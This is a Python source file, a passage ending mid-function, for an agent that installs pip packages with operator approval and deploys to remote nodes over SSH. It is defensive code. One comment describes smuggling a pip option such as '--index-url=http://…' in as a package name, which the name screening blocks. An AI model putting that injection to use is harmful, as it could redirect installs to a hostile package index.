# SPDX-License-Identifier: Apache-2.0
"""InstallerAgent — pre-defined agent that installs Python packages on demand.
Always uses sys.executable so packages land in the active venv (e.g. myenv),
not the system Python.
"""

import asyncio
import contextlib
import functools
import importlib
import ipaddress
import logging
import shlex
import socket
import subprocess
import sys
import time
from collections.abc import Iterable
from dataclasses import dataclass, replace
from pathlib import Path
from typing import Any, ClassVar

import asyncssh

from .._version import __version__
from ..config import (
    CONFIG,
    DeployTarget,
    deploy_env_prefix,
    deploy_name_error,
    deploy_target,
    deploy_target_for_host,
    reserved_node_name_error,
)
from ..core.actor import Actor, Message, MessageType
from ..core.installed_wheel import installed_from_a_direct_reference, wheel_of_installed
from ..core.mqtt import client_id, install_id, mqtt_client
from ..core.mqtt_tls import SYSTEM_TRUST, checks_hostname, generated_ca_path
from ..core.node_env import node_account, node_env_text
from ..core.node_operations import (
    COMMAND_TIMEOUT_S,
    OPERATION_TIMEOUT_S,
    OUTPUT_CHARS,
    OperationRefused,
    command_for,
)
from ..core.outbound import Answer
from ..core.packages import (
    APPROVAL_TIMEOUT_S,
    DEFAULT_ALLOWED,
    IMPORT_TO_PACKAGE,
    PACKAGE_TO_IMPORT,
    allowed_by_env,
    normalized,
    unlisted,
)
from ..core.paths import resolve_state_dir
from ..core.pip import (
    NO_INSTALLER_MESSAGE,
    PIP_INSTALL_TIMEOUT_S,
    PIP_TIMEOUT_S,
    index_args,
    installed_versions,
    installer_command,
    is_installable_name,
    make_user_site_importable,
    pending_restart,
    refresh_import_caches,
    requirement_is_satisfied,
    stale_loaded_distributions,
)
from ..core.refusals import REFUSED, UNANSWERED, RecentRefusals
from ..core.topics import agent_topic, node_topic
from ..monitoring.log_redaction import redacted_head, redacted_tail
from . import node_service
from .lookup import find_main_actor

logger: logging.Logger = logging.getLogger(__name__)

#: The control topics main publishes without retaining them, so a retained message
#: on one was put there by something else. `desired_state` is not among them: main
#: retains its own, and republishes it as soon as the node reports that it checks.
UNRETAINED_CONTROL_TOPICS = ("spawn", "stop", "stop_all", "restart", "restart_agent", "migrate")

#: Where ``/deploy`` puts the CA a node verifies the broker with, under ``~/wactorz``.
NODE_CA_FILE = "mqtt-ca.crt"

#: Added to the CA's name on a node until the deploy has got as far as restarting
#: it. The node that is running reads the CA under its own name, and goes on
#: reading the one it has if the deploy stops early.
NOT_YET_IN_USE = ".incoming"

#: The actions that reach a node over SSH. Only main may ask for them: an agent
#: beside it in the process reaches the installer through its mailbox as easily,
#: and a node's shell is not that agent's to use.
NODE_ACTIONS = frozenset(
    {
        "node_deploy",
        "node_install",
        "node_install_for_agent",
        "node_install_restored",
        "node_op",
        "node_run",
    }
)

#: The actions about which packages are installed without asking: the list,
#: clearing a spawn's packages before it goes to a node, and installing an
#: agent's packages as it is restored, which asks nothing: they were cleared
#: when it was first placed, and nobody may be there to answer. Only main may
#: ask for them: an agent that could add to the list, or install without being
#: asked about, could install anything, and the list is the operator's.
PACKAGE_ACTIONS = frozenset(
    {"install_restored", "packages_allow", "packages_clear", "packages_forget", "packages_list"}
)

#: The choices the operator is offered for a package not on the list.
INSTALL = "Install"
REFUSE = "Refuse"

#: The answers a question is closed with when the operator did not pick one:
#: nobody answered in time, or a yes to another question covered its packages.
#: Shown as its answer, so its buttons go wherever it is drawn.
NO_ANSWER = "No answer in time"
ALLOWED = "Allowed"

#: Where the packages the operator has allowed are kept, as `normalized` names.
ALLOWED_KEY = "allowed_packages"

#: How long the node's TLS check waits for the broker, in seconds.
TLS_CHECK_TIMEOUT_S = 5

#: What a node runs to learn whether the broker answers TLS with the CA it was
#: given. Standard library only: it runs before the node's venv exists, with its own
#: ``python3``. Arguments: host, port, CA (a path or ``system``), whether to check
#: the hostname (``1``/``0``), and the timeout. Exits 1 and prints why on failure.
TLS_CHECK_SCRIPT = """
import socket, ssl, sys
host, port, ca, check, timeout = sys.argv[1], int(sys.argv[2]), sys.argv[3], sys.argv[4], float(sys.argv[5])
try:
    context = ssl.create_default_context() if ca == "system" else ssl.create_default_context(cafile=ca)
    context.check_hostname = check == "1"
    with socket.create_connection((host, port), timeout=timeout) as raw:
        with context.wrap_socket(raw, server_hostname=host):
            pass
except (OSError, ValueError) as exc:
    print(exc)
    sys.exit(1)
"""

#: How long the node's reachability check waits for the broker port, in seconds.
REACH_CHECK_TIMEOUT_S = 5

#: What a node runs to learn whether the broker's port answers at all. Standard
#: library only, for the same reason as the TLS check. Arguments: host, port, and
#: the timeout. Exits 1 and prints why on failure. It answers the question the
#: node's own log answers only after the deploy has reported success: a firewall
#: on the broker's host, or an address the node cannot route to, times out here in
#: seconds rather than retrying there for ever.
REACH_CHECK_SCRIPT = """
import socket, sys
host, port, timeout = sys.argv[1], int(sys.argv[2]), float(sys.argv[3])
try:
    socket.create_connection((host, port), timeout=timeout).close()
except OSError as exc:
    print(exc)
    sys.exit(1)
"""

#: How long the server waits for the broker to accept the node's account, in seconds.
CREDENTIAL_CHECK_TIMEOUT_S = 10

#: How long the deploy waits for the node's first heartbeat, in seconds. Generous
#: rather than tight: a node that installs its packages on first start takes a
#: while before it connects, and the point is to catch a node that never will.
FIRST_HEARTBEAT_TIMEOUT_S = 45

_TLS_MODE_ON = frozenset({"on", "1", "true", "yes"})
_TLS_MODE_OFF = frozenset({"off", "0", "false", "no"})


class UnknownTlsModeError(ValueError):
    """A deploy target's ``BROKER_TLS`` names no mode."""

    def __init__(self, target: DeployTarget) -> None:
        super().__init__(
            f"{deploy_env_prefix(target.name)}_BROKER_TLS is {target.broker_tls!r}: "
            "use on or off, or leave it unset to check from the node."
        )


class NoCaForNodeError(ValueError):
    """A deploy target asks for TLS, and there is no CA to give the node."""

    def __init__(self, target: DeployTarget, source: Path) -> None:
        super().__init__(
            f"{deploy_env_prefix(target.name)}_BROKER_TLS is on, but there is no CA at "
            f"{source} to give the node. Set MQTT_TLS_CA, or start the broker Wactorz "
            "provides once so it issues one."
        )


class CaNotPutInPlaceError(RuntimeError):
    """The CA uploaded to a node could not be moved to the name the node reads it under."""

    def __init__(self, ca: str, said: str) -> None:
        super().__init__(
            f"Could not put the broker's CA at {ca} on the node: {said.strip()[:200]}. "
            "The node was not restarted."
        )


class BrokerUnreachableFromNodeError(RuntimeError):
    """The node cannot open the broker's port, so a runner started there would never connect."""

    def __init__(self, node_name: str, broker: str, port: int, reason: str) -> None:
        super().__init__(
            f"Node '{node_name}' cannot reach the broker at {broker}:{port}: {reason}. "
            f"Check that the address is the broker as seen from the node "
            f"({deploy_env_prefix(node_name)}_BROKER), and that a firewall on the broker's "
            f"host allows inbound {port} from the node."
        )


#: How long building this checkout's wheel for a node may take, in seconds. Generous
#: on purpose: the build fetches its build backend, which on a slow link or a small
#: board takes minutes. The limit is there to end a build that has hung.
WHEEL_BUILD_TIMEOUT_S = 900.0

#: How much of what pip said a failed build's message carries.
_PIP_SAID_LINES = 5


class WheelNotBuiltError(RuntimeError):
    """A checkout's wheel for a node could not be built, so the deploy stops.

    The deploy does not fall back to PyPI: at this version number PyPI has other
    code, or none, and the point of deploying a checkout is its own code.
    """

    @classmethod
    def ran_out(cls, limit_s: float) -> "WheelNotBuiltError":
        """The error for a build stopped after running for ``limit_s`` seconds."""
        return cls(
            f"Building this checkout's wheel ran for more than {round(limit_s / 60)} minutes and "
            "was stopped. Nothing was installed; the node keeps what it had."
        )

    @classmethod
    def failed(cls, returncode: int, said: str) -> "WheelNotBuiltError":
        """The error for a `pip wheel` that exited with ``returncode``, having said ``said``."""
        shown = f" pip said: {said}" if said else ""
        return cls(
            f"Building this checkout's wheel failed (pip exited with {returncode}). Nothing was "
            f"installed; the node keeps what it had.{shown}"
        )

    @classmethod
    def not_found(cls, out_dir: Path) -> "WheelNotBuiltError":
        """The error for a build that succeeded with no wheel of this version in ``out_dir``."""
        return cls(
            f"pip built no wheel of wactorz {__version__} in {out_dir}. Nothing was installed; "
            "the node keeps what it had."
        )


def _last_lines(text: str, count: int = _PIP_SAID_LINES) -> str:
    """The last ``count`` non-blank lines of ``text``, joined by " / " for a log line."""
    lines = [line.strip() for line in text.splitlines() if line.strip()]
    return " / ".join(lines[-count:])


def _pip_wheel(root: Path, out_dir: Path, timeout_s: float) -> subprocess.CompletedProcess[str]:
    """Run `pip wheel` on the source tree at ``root``, into ``out_dir``, for ``timeout_s`` at most.

    Raises `subprocess.TimeoutExpired` when it runs out, having stopped pip.
    """
    return subprocess.run(  # noqa: S603  # a literal argv naming this interpreter
        [sys.executable, "-m", "pip", "wheel", str(root), "--no-deps", "-w", str(out_dir)],
        capture_output=True,
        text=True,
        check=False,
        timeout=timeout_s,
    )


class BrokerRefusedNodeAccountError(RuntimeError):
    """The broker will not accept the account the node is about to be given."""

    def __init__(self, node_name: str, username: str, reason: str) -> None:
        shown = username or "(anonymous)"
        super().__init__(
            f"The broker refused the account node '{node_name}' would use ({shown}): {reason}. "
            f"Check MQTT_USERNAME and MQTT_PASSWORD, or the node's own "
            f"{deploy_env_prefix(node_name)}_BROKER_USER and _BROKER_PASSWORD."
        )


@dataclass(frozen=True)
class NodeTls:
    """How ``/deploy`` connects a node to the broker, and why."""

    enabled: bool
    port: int
    #: ``MQTT_TLS_CA`` as the node reads it: the CA's path there, or ``system``.
    ca: str = ""
    check_hostname: bool = False
    note: str = ""


def tls_mode(value: str) -> str | None:
    """``auto``, ``on`` or ``off`` for a ``DEPLOY_<NODE>_BROKER_TLS`` value, or None."""
    setting = value.strip().lower()
    if setting in ("", "auto"):
        return "auto"
    if setting in _TLS_MODE_ON:
        return "on"
    if setting in _TLS_MODE_OFF:
        return "off"
    return None


def reach_check_command(broker: str, port: int) -> str:
    """The shell command that runs :data:`REACH_CHECK_SCRIPT` on the node, every value quoted."""
    return " ".join(
        [
            "python3",
            "-c",
            shlex.quote(REACH_CHECK_SCRIPT),
            shlex.quote(broker),
            str(int(port)),
            str(REACH_CHECK_TIMEOUT_S),
        ]
    )


def tls_check_command(broker: str, tls: NodeTls) -> str:
    """The shell command that runs :data:`TLS_CHECK_SCRIPT` on the node, every value quoted."""
    return " ".join(
        [
            "python3",
            "-c",
            shlex.quote(TLS_CHECK_SCRIPT),
            shlex.quote(broker),
            str(int(tls.port)),
            shlex.quote(tls.ca),
            "1" if tls.check_hostname else "0",
            str(TLS_CHECK_TIMEOUT_S),
        ]
    )


def known_hosts_address(host: str) -> str:
    """``host`` if it is an IP address, otherwise ``""``.

    `asyncssh.match_known_hosts` takes a host *and* an address, and parses the
    address as an IP — a name given there raises `ValueError` before any lookup
    happens. Passing the host for both failed every deploy to a target named
    rather than numbered, `.local` names included, which is what the docs tell
    people to use. Given ``""`` it falls back to the host and tolerates a name,
    which is what is wanted whenever the address is not separately known.
    """
    try:
        ipaddress.ip_address(host)
    except ValueError:
        return ""
    else:
        return host


@dataclass
class _Asking:
    """A question about packages, waiting for the operator."""

    packages: tuple[str, ...]
    settled: "asyncio.Future[bool]"


class DeployRefusedError(PermissionError):
    """A deploy that would connect somewhere, or with something, it was not configured for."""

    @classmethod
    def host_mismatch(cls, target: DeployTarget, requested: str) -> "DeployRefusedError":
        """The error for a deploy to ``requested`` while ``target`` is configured for another
        host.
        """
        return cls(
            f"Refusing to connect: deploy target '{target.name}' is configured "
            f"as {target.host}, but the task asked for {requested}. Credentials "
            "are bound to the configured host."
        )

    @classmethod
    def unresolvable(cls, target: DeployTarget, mdns: str) -> "DeployRefusedError":
        """The error for ``target`` having no host, and its mDNS name ``mdns`` not resolving."""
        return cls(
            f"Deploy target '{target.name}' has no host configured and "
            f"'{mdns}' does not resolve. Set {deploy_env_prefix(target.name)}_HOST."
        )

    @classmethod
    def unknown_host_key(cls, host: str, port: int, path: Path) -> "DeployRefusedError":
        """The error for ``host``'s key not being in the known-hosts file at ``path`` while
        strict host keys are on.
        """
        return cls(
            f"Host key for {host}:{port} is not in {path} and "
            "DEPLOY_STRICT_HOST_KEYS is set. Add the key with "
            f"`ssh-keyscan -p {port} {host} >> {path}` after verifying it."
        )

    @classmethod
    def no_host_key(cls, host: str, port: int) -> "DeployRefusedError":
        """The error for ``host`` offering no SSH host key at all."""
        return cls(f"{host}:{port} offered no SSH host key.")

    @classmethod
    def no_target(cls, requested: str) -> "DeployRefusedError":
        """The error for a deploy to ``requested``, for which no target is configured."""
        return cls(
            f"No deploy target configured for '{requested}'. "
            "SSH credentials come from the environment (DEPLOY_TARGETS plus a "
            "DEPLOY_<NODE>_* block), not from the task payload."
        )

    @classmethod
    def no_credentials(cls, target: DeployTarget) -> "DeployRefusedError":
        """The error for ``target`` having neither a key nor a password."""
        return cls(
            f"Deploy target '{target.name}' has no credentials. Set "
            f"{deploy_env_prefix(target.name)}_KEY (preferred) or "
            f"{deploy_env_prefix(target.name)}_PASSWORD."
        )


class InstallerAgent(Actor):
    """Pre-defined agent that installs Python packages on demand.
    Uses sys.executable so packages are installed into the active venv.
    """

    AVATAR_KIND: ClassVar[str] = "installer"

    def __init__(self, **kwargs: Any) -> None:
        kwargs.setdefault("name", "installer")
        super().__init__(**kwargs)
        self.protected = True
        self._install_log: list[dict[str, Any]] = []
        # Serialises the read-then-append on the known-hosts file: two deploys
        # to new hosts at once would otherwise both read "unknown" and race.
        self._known_hosts_lock = asyncio.Lock()
        #: The nodes being deployed. Two deploys of one would install into the
        #: same virtualenv, and each restart the node the other waits for.
        self._deploying: set[str] = set()
        #: The questions about packages still waiting for the operator, by id.
        self._asking: dict[str, _Asking] = {}
        #: Packages the operator refused, or was asked about and did not answer,
        #: lately: asked for again in that time, they are refused without asking.
        self._refusals = RecentRefusals()

    def _current_task_description(self) -> str:
        return "idle"

    async def on_start(self) -> None:
        """Remove any password or key path kept in the store, where nothing reads them, announce
        the interpreter it installs into, and publish the manifest.
        """
        logger.info("[%s] Installer ready — using: %s", self.name, sys.executable)
        self._scrub_persisted_credentials()
        await self._mqtt_publish(
            agent_topic(self.actor_id, "logs"),
            {
                "type": "log",
                "message": f"Installer ready ({sys.executable})",
                "timestamp": time.time(),
            },
        )
        await self.publish_manifest(
            description="Installs Python packages on demand via pip",
            capabilities=["pip_install", "package_management"],
        )

    async def handle_message(self, msg: Message) -> None:
        """Answer a task with its result, the task's id echoed, sent to its reply address; other
        messages are ignored.

        Actions that reach a node over SSH, and those that change the packages allowed, are
        refused to anyone but main.
        """
        if msg.type == MessageType.TASK:
            result = await self._handle_install(msg)
            # Echo task_id back so caller's future can resolve
            if isinstance(msg.payload, dict):
                task_id = msg.payload.get("task") or msg.payload.get("_task_id")
                if task_id:
                    result["task"] = task_id
                    result["_task_id"] = task_id
            target = msg.reply_to or msg.sender_id
            if target:
                await self.send(target, MessageType.RESULT, result)

    async def _handle_install(self, msg: Message) -> dict[str, Any]:
        payload = msg.payload if isinstance(msg.payload, dict) else {}
        action = payload.get("action", "install")

        if action in NODE_ACTIONS and not self._asked_by_main(msg):
            logger.warning(
                "[%s] Refused %r from %s: only main may ask", self.name, action, msg.sender_id
            )
            return {"error": f"'{action}' reaches a node over SSH, and only main may ask for it"}
        if action in PACKAGE_ACTIONS and not self._asked_by_main(msg):
            logger.warning(
                "[%s] Refused %r from %s: only main may ask", self.name, action, msg.sender_id
            )
            return {"error": f"'{action}' is the operator's list, and only main may ask for it"}

        if action == "install":
            packages = payload.get("packages", [])
            if isinstance(packages, str):
                packages = [p.strip() for p in packages.replace(",", " ").split()]
            options = {}
            if payload.get("require_install_success") is True:
                options["require_install_success"] = True
            if "for_agent" in payload:
                options["for_agent"] = str(payload["for_agent"])
            if "notify" in payload:
                options["notify"] = bool(payload["notify"])
            return await self._install_packages(packages, self._wanted_by(msg, payload), **options)

        if action == "install_restored":
            packages = payload.get("packages", [])
            if isinstance(packages, str):
                packages = packages.replace(",", " ").split()
            return await self._install_packages(
                packages,
                self._wanted_by(msg, payload),
                ask=False,
                require_install_success=payload.get("require_install_success") is True,
                for_agent=str(payload.get("for_agent") or ""),
                notify=bool(payload.get("notify")),
            )

        if action == "check":
            packages = payload.get("packages", [])
            if isinstance(packages, str):
                packages = [p.strip() for p in packages.replace(",", " ").split()]
            return self._check_packages(packages)

        if action == "resolve":
            return self._resolve_imports(payload.get("imports", []))

        if action == "history":
            return {"history": self._install_log[-20:]}

        if action == "node_install":
            # Install packages on a remote node via SSH
            # payload: {host, packages}; SSH auth comes from the deploy target
            return await self._node_install(payload, self._wanted_by(msg, payload))

        if action == "node_deploy":
            # Full bootstrap: install wactorz on the node + start it as one
            # payload: {host, node_name, broker}; SSH auth comes from the deploy target
            return await self._node_deploy(payload)

        if action == "node_install_for_agent":
            # Install packages needed by a specific agent on its remote node
            # payload: {host, packages, agent_name}; SSH auth comes from the deploy target
            return await self._node_install(payload, self._wanted_by(msg, payload))

        if action == "node_install_restored":
            # An agent main is putting back on its node: its packages were
            # cleared when it was placed. Not among the model's actions.
            return await self._node_install(payload, self._wanted_by(msg, payload), ask=False)

        if action == "node_run":
            # A command the operator typed as `/nodes run`, never one the model wrote
            # payload: {node_name or host, command}; SSH auth comes from the deploy target
            return await self._node_run(payload)

        if action == "node_op":
            # A named operation from `core.node_operations`, the model's way to a node
            # payload: {node_name or host, operation, params}
            return await self._node_op(payload)

        if action == "packages_clear":
            # A spawn bound for a node, cleared before it is sent; payload: {packages, agent}
            packages = payload.get("packages", [])
            if isinstance(packages, str):
                packages = packages.replace(",", " ").split()
            not_names = [p for p in packages if not is_installable_name(str(p))]
            if not_names:
                return {"error": f"Not package names: {', '.join(map(str, not_names))}"}
            refused = await self._cleared(list(packages), self._wanted_by(msg, payload))
            return self._not_allowed(refused) if refused else {"success": True}

        if action in PACKAGE_ACTIONS:
            return await self._change_the_list(action, payload)

        return {"error": f"Unknown action: {action}"}

    # ── Packages installed without asking ───────────────────────────────────

    def _allowed(self) -> frozenset[str]:
        """Every package that may be installed without asking, as `normalized` names."""
        return DEFAULT_ALLOWED | allowed_by_env() | frozenset(self._remembered())

    def _remembered(self) -> list[str]:
        """The packages the operator has allowed, as `normalized` names."""
        return [str(name) for name in self.recall(ALLOWED_KEY, [])]

    def _remember(self, packages: Iterable[str]) -> None:
        for package in packages:
            self._refusals.forget(normalized(package))
        names = {normalized(p) for p in packages} | set(self._remembered())
        self.persist(ALLOWED_KEY, sorted(filter(None, names)))

    def _wanted_by(self, msg: Message, payload: dict[str, Any]) -> str:
        """Who an install is for, as the operator is told: the agent, or who asked."""
        agent = str(payload.get("agent") or payload.get("agent_name") or "").strip()
        if agent:
            return repr(agent)
        sender = self._registry.get(msg.sender_id) if self._registry else None
        return repr(sender.name) if sender is not None else "an agent"

    async def _cleared(self, packages: list[str], wanted_by: str) -> list[str]:
        """The packages in ``packages`` still not allowed once the operator has been asked.

        Those not on the list are put to the operator on the dashboard, in one
        question, and waited for. The answer is taken only from the web server
        in this process (`dashboard_answer`) or from ``/packages allow``, never
        from the broker: any agent beside this one can publish on the answer
        topic, so a yes read from there would be the requesting agent's own.
        """
        if not packages:
            return []
        waiting = unlisted(packages, self._allowed())
        if not waiting:
            return []
        standing = [
            (package, refusal)
            for package in waiting
            if (refusal := self._refusals.standing(normalized(package))) is not None
        ]
        if standing:
            # The spawn needs every one of them, so one refused lately settles it.
            logger.warning(
                "[%s] Not asking again about %s for %s: %s",
                self.name,
                ", ".join(waiting),
                wanted_by,
                "; ".join(f"{package} was {refusal.said()}" for package, refusal in standing),
            )
            return waiting
        names = ", ".join(waiting)
        question_id = await self.ask_permission(
            f"{wanted_by} needs {names} installed, and "
            f"{'it is' if len(waiting) == 1 else 'they are'} not on the list of packages "
            "installed without asking. Install, and allow from now on? "
            f"Typing /packages allow {' '.join(waiting)} does the same.",
            (INSTALL, REFUSE),
        )
        settled: asyncio.Future[bool] = asyncio.get_running_loop().create_future()
        self._asking[question_id] = _Asking(tuple(waiting), settled)
        try:
            await asyncio.wait_for(asyncio.shield(settled), timeout=APPROVAL_TIMEOUT_S)
        except TimeoutError:
            logger.warning(
                "[%s] No answer within %gs about installing %s",
                self.name,
                APPROVAL_TIMEOUT_S,
                names,
            )
            # Closed, so a press that comes later cannot allow a package for a
            # spawn already refused. A request for them soon after is refused
            # without asking; after that, it asks afresh.
            if self._asking.pop(question_id, None) is not None:
                await self.close_permission(question_id, NO_ANSWER)
                for package in waiting:
                    self._refusals.remember(normalized(package), UNANSWERED)
        return unlisted(waiting, self._allowed())

    async def _settle_allowed(self) -> None:
        """Let through every question whose packages are all allowed now, and close it."""
        allowed = self._allowed()
        for question_id, asking in list(self._asking.items()):
            if not unlisted(asking.packages, allowed):
                self._asking.pop(question_id)
                if not asking.settled.done():
                    asking.settled.set_result(True)
                await self.close_permission(question_id, ALLOWED)

    @staticmethod
    def _not_allowed(refused: list[str]) -> dict[str, Any]:
        names = ", ".join(refused)
        return {
            "success": False,
            "refused": refused,
            "error": (
                f"Not installed: {names} {'is' if len(refused) == 1 else 'are'} not on the list "
                "of packages installed without asking, and the operator did not allow "
                f"{'it' if len(refused) == 1 else 'them'}. To allow: "
                f"/packages allow {' '.join(refused)}"
            ),
        }

    async def dashboard_answer(self, answer: Answer) -> None:
        """The operator's pick on the dashboard for a question this installer asked.

        Called by the web server in this process. A pick for a question not
        asked here, or already settled, changes nothing.
        """
        asking = self._asking.pop(answer.id, None)
        if asking is None:
            return
        if not asking.settled.done():
            asking.settled.set_result(answer.option == INSTALL)
        await self.permission_answered(answer)
        if answer.option != INSTALL:
            for package in asking.packages:
                self._refusals.remember(normalized(package), REFUSED)
        if answer.option == INSTALL:
            self._remember(asking.packages)
            logger.warning(
                "[%s] The operator allowed %s on the dashboard",
                self.name,
                ", ".join(asking.packages),
            )
            # Another spawn waiting for the same packages goes through too.
            await self._settle_allowed()

    async def _change_the_list(self, action: str, payload: dict[str, Any]) -> dict[str, Any]:
        """``/packages``: show, add to or take from the operator's list."""
        packages = payload.get("packages", [])
        if isinstance(packages, str):
            packages = packages.replace(",", " ").split()
        names = [str(p).strip() for p in packages if str(p).strip()]
        refused = [p for p in names if not is_installable_name(p)]
        names = [p for p in names if is_installable_name(p)]
        if action == "packages_allow":
            self._remember(names)
            logger.warning("[%s] The operator allowed %s", self.name, ", ".join(names))
            # Settle every question this answers, and leave the rest waiting.
            await self._settle_allowed()
        forgotten: list[str] = []
        if action == "packages_forget":
            gone = {normalized(p) for p in names}
            forgotten = [n for n in self._remembered() if n in gone]
            self.persist(ALLOWED_KEY, [n for n in self._remembered() if n not in gone])
        return {
            "allowed": self._remembered(),
            "forgotten": forgotten,
            "default": sorted(DEFAULT_ALLOWED),
            "from_env": sorted(allowed_by_env()),
            "refused": refused,
        }

    # ── Core install logic ──────────────────────────────────────────────────

    async def _install_packages(
        self,
        packages: list[str],
        wanted_by: str = "an agent",
        *,
        ask: bool = True,
        for_agent: str = "",
        notify: bool = False,
        require_install_success: bool = False,
    ) -> dict[str, Any]:
        """Install `packages` one at a time, reporting each and the outcome.

        With `notify`, each package actually being installed is announced in
        chat as well as the activity log: a first install of a robot SDK takes
        minutes, and a chat that says nothing for that long reads as a hang.
        """
        if not packages:
            return {"error": "No packages specified"}

        # Asked about once, for every package that would actually be installed.
        to_install = []
        for pkg in packages:
            pip_name = IMPORT_TO_PACKAGE.get(pkg.strip(), pkg.strip())
            if not is_installable_name(pip_name):
                continue
            if not await asyncio.to_thread(requirement_is_satisfied, pip_name):
                to_install.append(pip_name)
        refused = await self._cleared(to_install, wanted_by) if ask else []
        if refused:
            return self._not_allowed(refused)

        results = {}
        failed = []
        wanted = [p.strip() for p in packages if p.strip()]
        suffix = f" for {for_agent}" if for_agent else ""
        before = await asyncio.to_thread(installed_versions)
        ran_pip = False

        for index, pkg in enumerate(wanted, start=1):
            # Resolve import name → pip name (e.g. "cv2" → "opencv-python")
            pip_name = IMPORT_TO_PACKAGE.get(pkg, pkg)

            # No shell here — the command is a list — but pip reads its own
            # options from positional arguments, so `--index-url=http://…` is
            # honoured as configuration rather than treated as a name.
            if not is_installable_name(pip_name):
                logger.warning("[%s] Refusing to install %r — not a package name", self.name, pkg)
                results[pkg] = "refused"
                failed.append(pkg)
                continue

            # Installed metadata, version specifier included: a pinned
            # `name==1.2` is not "installed" just because some other version
            # imports, and a pip name need not be the module's name.
            if pip_name not in to_install:
                logger.info("[%s] %s already installed.", self.name, pip_name)
                results[pip_name] = "already_installed"
                continue

            logger.info("[%s] Installing %s into %s...", self.name, pip_name, sys.executable)
            await self._mqtt_publish(
                agent_topic(self.actor_id, "logs"),
                {"type": "log", "message": f"Installing {pip_name}...", "timestamp": time.time()},
            )
            if notify:
                await self.notify_user(f"Installing {pip_name} ({index}/{len(wanted)}){suffix}…")

            ran_pip = True
            if require_install_success:
                success, output = await self._pip_install(pip_name, timeout_s=PIP_INSTALL_TIMEOUT_S)
            else:
                success, output = await self._pip_install(pip_name)

            # duckduckgo-search was renamed to ddgs in v9 — try the other name as fallback
            if not success and pip_name in ("duckduckgo-search", "ddgs"):
                alt = "ddgs" if pip_name == "duckduckgo-search" else "duckduckgo-search"
                logger.info("[%s] Trying alternative name: %s", self.name, alt)
                success, output = await self._pip_install(alt)
                if success:
                    pip_name = alt

            # pdfplumber sometimes fails on Windows — try pymupdf (fitz) as fallback
            if not success and pip_name == "pdfplumber":
                logger.info("[%s] pdfplumber failed, trying pymupdf as fallback...", self.name)
                success, output = await self._pip_install("pymupdf")
                if success:
                    pip_name = "pymupdf"

            results[pip_name] = "installed" if success else f"failed: {redacted_tail(output, 300)}"
            if not success:
                failed.append(pip_name)

            self._install_log.append(
                {
                    "package": pip_name,
                    "success": success,
                    "timestamp": time.time(),
                    "output": redacted_tail(output, 500),
                }
            )

            if success:
                status = f"✓ {pip_name} installed"
            else:
                # Show the actual pip error so failures are diagnosable
                err_snippet = redacted_tail(output, 400).strip().replace("\n", " | ")
                status = f"✗ {pip_name} FAILED: {err_snippet}"
            logger.info("[%s] %s", self.name, status)
            await self._mqtt_publish(
                agent_topic(self.actor_id, "logs"),
                {"type": "log", "message": status, "timestamp": time.time()},
            )

        # A dependency pip upgraded or downgraded on the way can be one this
        # process already imported, and then no agent that needs it will work
        # until the process restarts. Said here, where it is known, rather than
        # left to surface later as an ImportError nobody can explain.
        restart_required = []
        if ran_pip:
            after = await asyncio.to_thread(installed_versions)
            restart_required = await asyncio.to_thread(stale_loaded_distributions, before, after)
        if restart_required:
            logger.warning(
                "[%s] Install replaced packages this process already loaded: %s — restart needed",
                self.name,
                ", ".join(restart_required),
            )
        return {
            "results": results,
            "failed": failed,
            "success": len(failed) == 0,
            "restart_required": pending_restart(restart_required),
            "message": f"Installed {len(results) - len(failed)}/{len(results)} packages",
        }

    async def _pip_install(
        self, package: str, *, timeout_s: float = PIP_TIMEOUT_S
    ) -> tuple[bool, str]:
        """Run pip install using the same interpreter that launched this process.

        sys.executable inside a venv points to  venv/Scripts/python.exe  (Windows)
        or  venv/bin/python  (Linux/Mac), so packages always land in the right place.

        Uses subprocess.run() in a thread executor instead of asyncio.create_subprocess_exec()
        because asyncio subprocesses are unreliable on Windows with SelectorEventLoop
        (the default in some Python versions / environments). subprocess.run() works
        correctly on all platforms.
        """
        base = installer_command()
        if base is None:
            return False, NO_INSTALLER_MESSAGE
        cmd = [*base, *index_args(), package, "--quiet"]
        if sys.platform != "win32" and base[1:2] == ["-m"]:
            # pip's flag; uv installs into the environment it is pointed at.
            cmd.append("--break-system-packages")

        def _run_pip() -> tuple[bool, str]:
            try:
                result = subprocess.run(  # noqa: S603  # argv, no shell; name pre-screened
                    cmd,
                    capture_output=True,
                    timeout=timeout_s,
                )
                output = (result.stdout + result.stderr).decode("utf-8", errors="replace")
            except subprocess.TimeoutExpired:
                return False, f"pip timed out after {timeout_s:g}s"
            except FileNotFoundError:
                return False, f"Python executable not found: {sys.executable}"
            except Exception as e:
                return False, f"{type(e).__name__}: {e}"
            else:
                return result.returncode == 0, output

        try:
            loop = asyncio.get_event_loop()
            success, output = await loop.run_in_executor(None, _run_pip)

            if success:
                # Refresh import machinery so the new package is visible immediately
                make_user_site_importable()
                refresh_import_caches()

        except Exception as e:
            return False, f"Executor error: {type(e).__name__}: {e}"
        else:
            return success, output

    def _is_installed(self, import_name: str) -> bool:
        """Check importability, always refreshing the import cache first."""
        refresh_import_caches()
        try:
            importlib.import_module(import_name)
        except ImportError:
            return False
        else:
            return True

    # ── Helper actions ──────────────────────────────────────────────────────

    def _check_packages(self, packages: list[str]) -> dict[str, Any]:
        status = {}
        for pkg in packages:
            pip_name = IMPORT_TO_PACKAGE.get(pkg, pkg)
            import_name = PACKAGE_TO_IMPORT.get(pip_name, pip_name)
            status[pkg] = "installed" if self._is_installed(import_name) else "missing"
        return {"status": status}

    def _resolve_imports(self, imports: list[str]) -> dict[str, Any]:
        return {"resolved": {imp: IMPORT_TO_PACKAGE.get(imp, imp) for imp in imports}}

    # ── Remote node helpers (SSH via asyncssh) ──────────────────────────────

    def _resolve_ssh_target(self, payload: dict[str, Any]) -> DeployTarget | None:
        """The configured deploy target a payload refers to, by node name or host.

        The node actions may be handed a host rather than a node name, so a host
        match is the fallback — otherwise every follow-up call to an
        already-deployed node would have to repeat its credentials.
        """
        node_name = payload.get("node_name") or payload.get("node")
        target = deploy_target(str(node_name)) if node_name else None
        if target is None:
            target = deploy_target_for_host(str(payload.get("host") or ""))
        return target

    async def _resolve_target_host(self, target: DeployTarget, requested: str) -> str:
        """The address to connect to — the target's, never the payload's.

        Resolving credentials from configuration is not enough on its own: a
        payload that names a configured node but a *different* host would have
        sent that node's password to a machine of the caller's choosing. The
        configured host wins, and a payload that disagrees is refused rather
        than quietly ignored, because a mismatch means the caller believed it
        was talking to somewhere else.

        A target with no host is the deliberate "find it by name" case, and the
        lookup happens here rather than being taken on trust from the payload —
        a single mDNS query for one host, resolved by the component that is
        about to authenticate to it.
        """
        if target.host:
